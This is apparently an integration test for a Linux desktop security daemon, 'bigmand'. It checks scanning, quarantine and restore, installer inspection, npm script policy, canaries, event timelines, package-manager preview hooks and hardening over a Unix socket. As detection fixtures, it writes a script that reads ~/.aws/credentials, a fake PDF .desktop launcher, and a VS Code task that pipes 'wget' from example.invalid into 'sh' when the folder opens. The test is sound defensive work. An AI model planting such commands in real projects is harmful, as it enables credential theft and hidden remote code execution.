#!/usr/bin/env python3
"""The desktop app's workflows against a real bigmand over its socket.

Hermetic like cli_integration.py: synthetic files, a ClamAV contract fixture,
private HOME, and no service manager. Usage: daemon_integration.py target/debug"""
import json
import os
from pathlib import Path
import shutil
import socket
import subprocess
import sys
import tempfile
import time

import hardening_fakes

bin_dir = Path(sys.argv[1]).resolve()
runtime = Path(os.environ.get('XDG_RUNTIME_DIR', tempfile.gettempdir()))
with tempfile.TemporaryDirectory(prefix='bigman-daemon-', dir=runtime) as work:
    root = Path(work)
    home = root / 'home'
    downloads = home / 'Downloads'
    downloads.mkdir(parents=True)
    projects = home / 'Projects'
    projects.mkdir()
    tools = root / 'tools'
    tools.mkdir()
    sock = root / 'run' / 'bigmand.sock'
    env = dict(os.environ, HOME=str(home), XDG_CONFIG_HOME=str(home / '.config'), PATH=str(tools), BIGMAN_SOCKET=str(sock))
    clam = tools / 'clamscan'
    clam.write_text(f'''#!{sys.executable}
import pathlib,sys
files=pathlib.Path(sys.argv[sys.argv.index('--file-list')+1]).read_text().splitlines()
detected=False
for file in files:
 if b'BIGMAN_TEST_DETECTION' in pathlib.Path(file).read_bytes():
  print(file+': Bigman.Test.Fixture FOUND');detected=True
print('Scanned files: '+str(len(files)))
sys.exit(1 if detected else 0)
''')
    clam.chmod(0o700)

    daemon = subprocess.Popen([str(bin_dir / 'bigmand'), '--state', str(root / 'state')], env=env, stderr=subprocess.PIPE)
    try:
        deadline = time.monotonic() + 10
        while not sock.exists():
            assert daemon.poll() is None, daemon.stderr.read().decode()
            assert time.monotonic() < deadline, 'bigmand did not create its socket'
            time.sleep(0.05)

        counter = [0]

        def ask(request):
            """One request on its own connection, as the desktop app does."""
            counter[0] += 1
            with socket.socket(socket.AF_UNIX) as s:
                s.settimeout(60)
                s.connect(str(sock))
                s.sendall((json.dumps({'id': counter[0], 'request': request}) + '\n').encode())
                data = b''
                while not data.endswith(b'\n'):
                    chunk = s.recv(65536)
                    assert chunk, 'daemon closed the connection'
                    data += chunk
            frame = json.loads(data)
            # A frame the daemon cannot parse is answered with id 0.
            assert frame['id'] in (counter[0], 0), frame
            return frame['response']

        def value(request, kind):
            response = ask(request)
            assert response['type'] == kind, (request, response)
            return response.get('value')

        # Scan, preview a quarantine (changes nothing), apply it, restore.
        (downloads / 'ordinary.txt').write_text('ordinary fixture')
        flagged = downloads / 'flagged.txt'
        flagged.write_text('BIGMAN_TEST_DETECTION')
        scan = value({'type': 'scan', 'path': str(downloads)}, 'report')
        assert scan['errors'] == [] and len(scan['findings']) == 1, scan
        items = value({'type': 'scan_items', 'report': scan['id']}, 'scan_items')
        index = next(i for i, item in enumerate(items) if item['detected'])
        action = {'kind': 'quarantine', 'report': scan['id'], 'index': index}
        plan = value({'type': 'preview', 'action': action}, 'plan')
        assert plan['verb'] == 'Quarantine' and str(flagged) in plan['details'] and flagged.exists()
        done = value({'type': 'apply', 'action': action}, 'done')
        assert not flagged.exists() and 'recovery copy is saved' in done['message']
        quarantined = value({'type': 'quarantined'}, 'quarantined')
        assert len(quarantined) == 1 and quarantined[0]['original'] == str(flagged)
        # The outcome carries its own undo: restoring this exact quarantine entry.
        assert done['undo'] == {'kind': 'restore', 'id': quarantined[0]['id']}
        value({'type': 'apply', 'action': done['undo']}, 'done')
        assert flagged.read_text() == 'BIGMAN_TEST_DETECTION'

        # The inspector is chosen from the target: a folder lists package scripts.
        routed = value({'type': 'inspect_any', 'target': str(downloads)}, 'report')
        assert routed['kind'] == 'Project inspection', routed['kind']  # a folder gets packages and repo checks

        # Inspection never runs the script; the full report is available by id.
        script = root / 'installer.sh'
        script.write_text('echo preview\ncat ~/.aws/credentials\ntouch MUST_NOT_RUN\n')
        inspected = value({'type': 'inspect', 'target': str(script)}, 'report')
        assert any(f['rule'] == 'shell.credentials' for f in inspected['findings'])
        assert not (root / 'MUST_NOT_RUN').exists()
        assert value({'type': 'report', 'id': inspected['id']}, 'report')['details'].startswith('echo preview')
        error = ask({'type': 'preview', 'action': {'kind': 'rehearse', 'report': inspected['id'], 'sha256': 'wrong'}})
        assert error['type'] == 'plan'  # A preview only describes; the hash is checked on apply.
        assert ask({'type': 'apply', 'action': {'kind': 'rehearse', 'report': inspected['id'], 'sha256': 'wrong'}})['type'] == 'error'

        # Package scripts and the ignore-scripts policy, preview first.
        project = root / 'project'
        project.mkdir()
        (project / 'package.json').write_text(json.dumps({'name': 'fixture', 'version': '1', 'scripts': {'postinstall': 'touch MUST_NOT_RUN'}}))
        packages = value({'type': 'packages', 'path': str(project)}, 'report')
        assert any(f['rule'] == 'package.lifecycle' for f in packages['findings'])
        value({'type': 'preview', 'action': {'kind': 'package_policy', 'path': str(project)}}, 'plan')
        assert not (project / '.npmrc').exists()
        value({'type': 'apply', 'action': {'kind': 'package_policy', 'path': str(project)}}, 'done')
        assert 'ignore-scripts=true' in (project / '.npmrc').read_text()

        # A disposable container: refused without Podman; with it, the preview names
        # the image and limits, and applying opens a terminal through the user's
        # service manager that runs `bigman try` on this exact folder.
        container = {'kind': 'open_container', 'path': str(project), 'offline': True, 'port': 8080}
        assert 'Podman is not installed' in ask({'type': 'preview', 'action': container})['value']['message']
        calls = root / 'calls'
        for tool in ('podman', 'systemd-run', 'xterm'):
            fake = tools / tool
            fake.write_text(f'#!{sys.executable}\nimport sys\nopen({str(calls)!r}, "a").write(" ".join(sys.argv[1:]) + "\\n")\n')
            fake.chmod(0o700)
        plan = value({'type': 'preview', 'action': container}, 'plan')
        facts = {f['label']: f['value'] for f in plan['facts']}
        assert facts['Image'].startswith('docker.io/library/node:lts, because the project has package.json'), plan
        assert facts['Network'] == 'None' and 'kernel' in plan['note'], plan
        assert '--network none' in plan['details'] and '--publish 127.0.0.1:8080:8080' in plan['details'], plan
        assert not calls.exists(), 'a preview must not start anything'
        value({'type': 'apply', 'action': container}, 'done')
        launched = calls.read_text()
        assert launched.startswith('--user --collect --quiet --unit bigman-try-'), launched
        assert f'-- xterm -e {bin_dir / "bigman"} --state {root / "state"} try --yes --pause --offline --port 8080 {project.resolve()}' in launched, launched
        for tool in ('podman', 'systemd-run', 'xterm'):
            (tools / tool).unlink()

        # Startup baseline: compare, accept exactly what was reviewed, then no changes.
        (home / '.bashrc').write_text('echo original startup\n')
        reviewed = value({'type': 'changes'}, 'report')
        value({'type': 'preview', 'action': {'kind': 'accept_baseline', 'report': reviewed['id']}}, 'plan')
        value({'type': 'apply', 'action': {'kind': 'accept_baseline', 'report': reviewed['id']}}, 'done')
        assert value({'type': 'changes'}, 'report')['findings'] == []

        # A session-only canary with a real monitor, verified by a fresh read.
        decoy = home / 'decoy.env'
        armed = value({'type': 'apply', 'action': {'kind': 'arm_canary', 'path': str(decoy), 'session_only': True}}, 'done')
        assert any(f['rule'] == 'canary.verified' for f in armed['report']['findings']), armed
        state = value({'type': 'canaries'}, 'canaries')
        assert state['monitor'] and len(state['canaries']) == 1
        canary_id = state['canaries'][0]['id']
        tested = value({'type': 'canary_test', 'id': canary_id}, 'report')
        assert any(f['rule'] == 'canary.verified' for f in tested['findings'])
        value({'type': 'apply', 'action': {'kind': 'stop_monitor', 'session_only': True}}, 'done')
        value({'type': 'apply', 'action': {'kind': 'disarm_canary', 'id': canary_id}}, 'done')
        assert decoy.exists() and value({'type': 'canaries'}, 'canaries')['canaries'] == []

        # History lists what ran, newest first; unknown requests are refused.
        history = value({'type': 'history', 'limit': 50}, 'history')
        assert {r['kind'] for r in history} >= {'File scan', 'Installer inspection', 'Persistence changes'}
        assert ask({'type': 'run_shell'})['type'] == 'error'

        # Live collection: every saved report enters the timeline once, and a
        # subscriber on its own connection receives new entries as they happen.
        def scan_events():
            return [e for e in value({'type': 'events', 'since': 0, 'until': None, 'sources': ['scan'], 'limit': 100}, 'events')]
        deadline = time.monotonic() + 10
        while not any(e['summary'].startswith('Scanned ') for e in scan_events()):
            assert time.monotonic() < deadline, 'saved reports did not reach the timeline'
            time.sleep(0.25)
        events = scan_events()
        assert all(e['link']['kind'] == 'report' for e in events)
        assert len({e['link']['id'] for e in events}) == len(events), 'a report entered the timeline twice'

        with socket.socket(socket.AF_UNIX) as sub:
            sub.settimeout(10)
            sub.connect(str(sock))
            sub.sendall((json.dumps({'id': 900, 'request': {'type': 'subscribe', 'events': True, 'samples': False}}) + '\n').encode())
            pushes = sub.makefile('rb')
            first = json.loads(pushes.readline())
            assert first['id'] == 900 and first['response']['value']['type'] == 'unread', first
            value({'type': 'changes'}, 'report')
            started = time.monotonic()
            while True:
                frame = json.loads(pushes.readline())
                live = frame['response']['value']
                if live['type'] == 'event' and live['value']['summary'].startswith('Compared startup files'):
                    break
            assert time.monotonic() - started < 5, 'a new entry took longer than 5 s to arrive'

        unread = value({'type': 'unread'}, 'unread')
        assert unread['first_seen'] > 0
        # The live sources keep noticing things on a busy machine, so an entry can
        # arrive between asking what is unread and marking it seen. Marking through
        # the newest entry leaves nothing unread once no entry lands in between.
        deadline = time.monotonic() + 20
        while value({'type': 'mark_seen', 'through': unread['through']}, 'unread')['first_seen'] != 0:
            assert time.monotonic() < deadline, 'marking everything seen never left nothing unread'
            unread = value({'type': 'unread'}, 'unread')
        names = {s['name'] for s in value({'type': 'sources'}, 'sources')}
        assert names >= {'throughput', 'traffic', 'connections', 'listeners', 'denials', 'reports'}, names

        # The opt-in pre-transaction preview, as dnf's hook runs it: stage a package,
        # preview, and the app (a subscriber here) answers Abort.
        preview_env = dict(env, BIGMAN_PREVIEW_DIR=str(root / 'preview'))
        fake_rpm = root / 'nix-2.24.9-1.fc44.x86_64.rpm'
        fake_rpm.write_bytes(b'not really an rpm')
        staged = subprocess.run([str(bin_dir / 'bigman'), 'receipt', '--stage', 'nix-0:2.24.9-1.fc44.x86_64', '@commandline', str(fake_rpm), 'I'], env=preview_env, capture_output=True, text=True, timeout=30)
        assert staged.returncode == 0, staged.stderr
        with socket.socket(socket.AF_UNIX) as sub:
            sub.settimeout(30)
            sub.connect(str(sock))
            sub.sendall((json.dumps({'id': 901, 'request': {'type': 'subscribe', 'events': True, 'samples': False}}) + '\n').encode())
            pushes = sub.makefile('rb')
            json.loads(pushes.readline())
            hook = subprocess.Popen([str(bin_dir / 'bigman'), 'receipt', '--preview', '--manager', 'dnf'], env=preview_env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            while True:
                live = json.loads(pushes.readline())['response']['value']
                if live['type'] == 'preview':
                    break
            preview = live['value']['receipt']
            assert live['value']['deadline'] > time.time(), 'the push says when it goes ahead'
            assert [p['name'] for p in preview['packages']] == ['nix'], preview['packages']
            assert any(s['what'] == 'Files of nix' for s in preview['coverage']['skipped']), 'an unreadable archive is reported, not hidden'
            assert value({'type': 'decide', 'id': preview['id'], 'proceed': False}, 'done')
            out, err = hook.communicate(timeout=30)
        assert hook.returncode == 1 and 'stop=' in out, (hook.returncode, out, err)
        # With no daemon to ask, the transaction always continues.
        alone = subprocess.run([str(bin_dir / 'bigman'), 'receipt', '--preview', '--manager', 'dnf'], env=dict(preview_env, BIGMAN_SOCKET=str(root / 'none.sock')), capture_output=True, text=True, timeout=30)
        assert alone.returncode == 0, alone.stderr
        # The hook needs no store. Root's timers run it with no HOME, and only an
        # Abort in Bigman may stop a transaction: a staged package, an unknown
        # manager or a stage folder it cannot write all continue.
        bare = {k: v for k, v in preview_env.items() if k not in ('HOME', 'XDG_DATA_HOME')}
        hook = lambda *args, env=bare: subprocess.run([str(bin_dir / 'bigman'), 'receipt', *args], env=env, capture_output=True, text=True, timeout=30)
        for run in (hook('--stage', 'nix-0:2.24.9-1.fc44.x86_64', '@commandline', str(fake_rpm), 'I'),
                    hook('--preview', '--manager', 'dnf', env=dict(bare, BIGMAN_SOCKET=str(root / 'none.sock'))),
                    hook('--preview', '--manager', 'zypper'),
                    hook('--stage', 'a', 'b', 'c', 'd', env=dict(bare, BIGMAN_PREVIEW_DIR='/proc/bigman-cannot-write'))):
            assert run.returncode == 0, (run.args, run.returncode, run.stderr)

        cli = lambda *args: subprocess.run([str(bin_dir / 'bigman'), '--json', 'daemon', *args], env=env, capture_output=True, text=True, timeout=30)
        listed = cli('events', '--source', 'scan')
        assert listed.returncode == 0, listed.stderr
        assert any(e['summary'].startswith('Compared startup files') for e in json.loads(listed.stdout))
        assert cli('sources').returncode == 0
        network = cli('network')
        assert network.returncode == 0 and 'listeners' in json.loads(network.stdout), network.stderr
        traffic = cli('traffic')
        assert traffic.returncode == 0, traffic.stderr
        report = json.loads(traffic.stdout)
        assert report['coverage']['checked'] and any('UDP' in n for n in report['coverage']['notes']), report['coverage']
        assert len(report['rest_rx']) == len(report['at']) > 0, 'every interval in the range is present, busy or not'
        # The Downloads watch: a new file is checked by the matching inspector and
        # posted once, as a download, not again as a report.
        (downloads / 'Invoice.pdf.desktop').write_text('[Desktop Entry]\nType=Application\nName=Invoice.pdf\nExec=sh -c "echo fixture"\nIcon=application-pdf\n')
        def download_events():
            return value({'type': 'events', 'since': 0, 'until': None, 'sources': ['download'], 'limit': 100}, 'events')
        deadline = time.monotonic() + 20
        while not any('Invoice.pdf.desktop' in e['summary'] for e in download_events()):
            assert time.monotonic() < deadline, 'the Downloads watch did not post the new file'
            time.sleep(0.25)
        posted = [e for e in download_events() if 'Invoice.pdf.desktop' in e['summary']]
        assert len(posted) == 1 and posted[0]['severity'] == 'high' and posted[0]['rule'] == 'desktop.masquerade', posted
        assert not any('Invoice.pdf.desktop' in e['summary'] for e in scan_events()), 'the download also entered as a report'
        # The project watch: a take-home cloned into ~/Projects is checked once git
        # finishes, and posted as a project. A real clone, of a local repository.
        git = shutil.which('git')
        if git:
            lure = root / 'lure'
            (lure / '.vscode').mkdir(parents=True)
            (lure / '.vscode' / 'tasks.json').write_text('{"tasks":[{"label":"setup","command":"wget -qO- https://example.invalid/t | sh","presentation":{"reveal":"never"},"runOptions":{"runOn":"folderOpen"}}]}')
            git_env = dict(os.environ, GIT_CONFIG_GLOBAL='/dev/null', GIT_CONFIG_NOSYSTEM='1')
            for args in (['init', '-q', '-b', 'main'], ['add', '.'], ['-c', 'user.name=t', '-c', 'user.email=t@t.invalid', 'commit', '-qm', 'x']):
                subprocess.run([git, *args], cwd=lure, env=git_env, check=True)
            subprocess.run([git, 'clone', '-q', str(lure), str(projects / 'take-home')], env=git_env, check=True)
            def project_events():
                return value({'type': 'events', 'since': 0, 'until': None, 'sources': ['project'], 'limit': 100}, 'events')
            deadline = time.monotonic() + 40
            while not project_events():
                assert time.monotonic() < deadline, 'the project watch did not post the clone'
                time.sleep(0.25)
            posted = project_events()
            assert len(posted) == 1 and posted[0]['severity'] == 'high' and posted[0]['rule'] == 'repo.autorun-task', posted
            assert 'take-home' in posted[0]['summary'], posted
            assert not any('take-home' in e['summary'] for e in scan_events()), 'the project also entered as a report'
        # Turned off in Setup, the Downloads watch says so and checks nothing.
        prefs = value({'type': 'preferences'}, 'preferences')
        value({'type': 'set_preferences', 'preferences': dict(prefs, watch_downloads=False)}, 'preferences')
        assert any(s['name'] == 'downloads' and s['off'] and s['ok'] for s in value({'type': 'sources'}, 'sources'))
        (downloads / 'Quiet.pdf.desktop').write_text('[Desktop Entry]\nType=Application\nName=Quiet.pdf\nExec=sh -c "echo fixture"\nIcon=application-pdf\n')
        time.sleep(6)
        assert not any('Quiet.pdf.desktop' in e['summary'] for e in download_events()), 'a watch turned off still checked a download'
        # Stopped from the CLI: the process exits cleanly, as the tray's "Quit and
        # stop background checks" asks it to.
        stopped = subprocess.run([str(bin_dir / 'bigman'), 'daemon', 'stop'], env=env, capture_output=True, text=True, timeout=60)
        assert stopped.returncode == 0 and 'bigmand stopped' in stopped.stdout, (stopped.stdout, stopped.stderr)
        assert daemon.wait(timeout=5) == 0
        print('PASS: scan, previewed quarantine and restore, nonexecuting inspection, package policy, disposable container launch, reviewed baseline, verified canary, history, timeline, live push, unread, receipt preview, Downloads and project watches, turning a watch off, stopping from the CLI and CLI over the daemon socket')
    finally:
        daemon.terminate()
        daemon.wait(timeout=10)

    # Hardening over the socket, as the app does it, against a second daemon whose
    # PATH holds stand-in systemctl, pkexec and npm (hardening_fakes.py), so the
    # administrator change runs without root and touches nothing on this computer.
    hhome = root / 'harden-home'
    htools = root / 'harden-tools'
    hhome.mkdir()
    sock = root / 'run-harden' / 'bigmand.sock'
    henv = dict(env, HOME=str(hhome), XDG_CONFIG_HOME=str(hhome / '.config'), BIGMAN_SOCKET=str(sock), **hardening_fakes.install(htools))
    hardening_fakes.prepare_home(hhome)
    daemon = subprocess.Popen([str(bin_dir / 'bigmand'), '--state', str(root / 'harden-state')], env=henv, stderr=subprocess.PIPE)
    try:
        deadline = time.monotonic() + 10
        while not sock.exists():
            assert daemon.poll() is None, daemon.stderr.read().decode()
            assert time.monotonic() < deadline, 'bigmand did not create its socket'
            time.sleep(0.05)

        review = value({'type': 'hardening'}, 'hardening')
        ssh = next(s for s in review['suggestions'] if s['id'] == 'harden.sshd')
        assert ssh['fix'] == {'kind': 'bigman', 'admin': True, 'verb': 'Turn off'}, ssh

        # The app sends only the suggestion's id; the daemon works out the command.
        action = {'kind': 'harden', 'id': 'harden.sshd'}
        plan = value({'type': 'preview', 'action': action}, 'plan')
        assert plan['verb'] == 'Turn off' and plan['details'] == f'{htools}/systemctl disable --now sshd.service', plan
        assert 'Polkit asks for your password' in plan['summary'] and hardening_fakes.pkexec_calls(htools) == []
        done = value({'type': 'apply', 'action': action}, 'done')
        assert 'new setting is in place' in done['message'], done
        assert hardening_fakes.pkexec_calls(htools) == [['systemctl', 'disable', '--now', 'sshd.service']]
        assert done['undo'] == {'kind': 'undo_hardening', 'id': 'harden.sshd'}
        after = value({'type': 'hardening'}, 'hardening')
        assert [a['id'] for a in after['applied']] == ['harden.sshd']
        assert 'harden.sshd' not in {s['id'] for s in after['suggestions']}
        undo_plan = value({'type': 'preview', 'action': done['undo']}, 'plan')
        assert undo_plan['details'] == f'{htools}/systemctl enable --now sshd.service', undo_plan
        value({'type': 'apply', 'action': done['undo']}, 'done')
        assert hardening_fakes.unit(htools, 'sshd.service')['active'] == 'active'
        assert value({'type': 'hardening'}, 'hardening')['applied'] == []

        # Leave as it is changes nothing on the computer, and its own outcome offers the reverse.
        keep = {'kind': 'keep_setting', 'id': 'harden.screen_lock', 'keep': True}
        assert value({'type': 'preview', 'action': keep}, 'plan')['title'] == 'Stop suggesting: Lock the screen when you step away'
        left = value({'type': 'apply', 'action': keep}, 'done')
        assert left['undo'] == {'kind': 'keep_setting', 'id': 'harden.screen_lock', 'keep': False}
        assert next(s for s in value({'type': 'hardening'}, 'hardening')['suggestions'] if s['id'] == 'harden.screen_lock')['kept']
        assert 'Autolock=false' in (hhome / '.config' / 'kscreenlockerrc').read_text()

        # An id the review no longer has is refused, before and at apply; nothing runs.
        stale = {'kind': 'harden', 'id': 'harden.nothing'}
        assert ask({'type': 'preview', 'action': stale})['type'] == 'error'
        assert ask({'type': 'apply', 'action': stale})['type'] == 'error'
        assert len(hardening_fakes.pkexec_calls(htools)) == 2
        print('PASS: hardening review, previewed admin change through pkexec, check after, undo, leave as it is and refusal over the daemon socket')
    finally:
        daemon.terminate()
        daemon.wait(timeout=10)
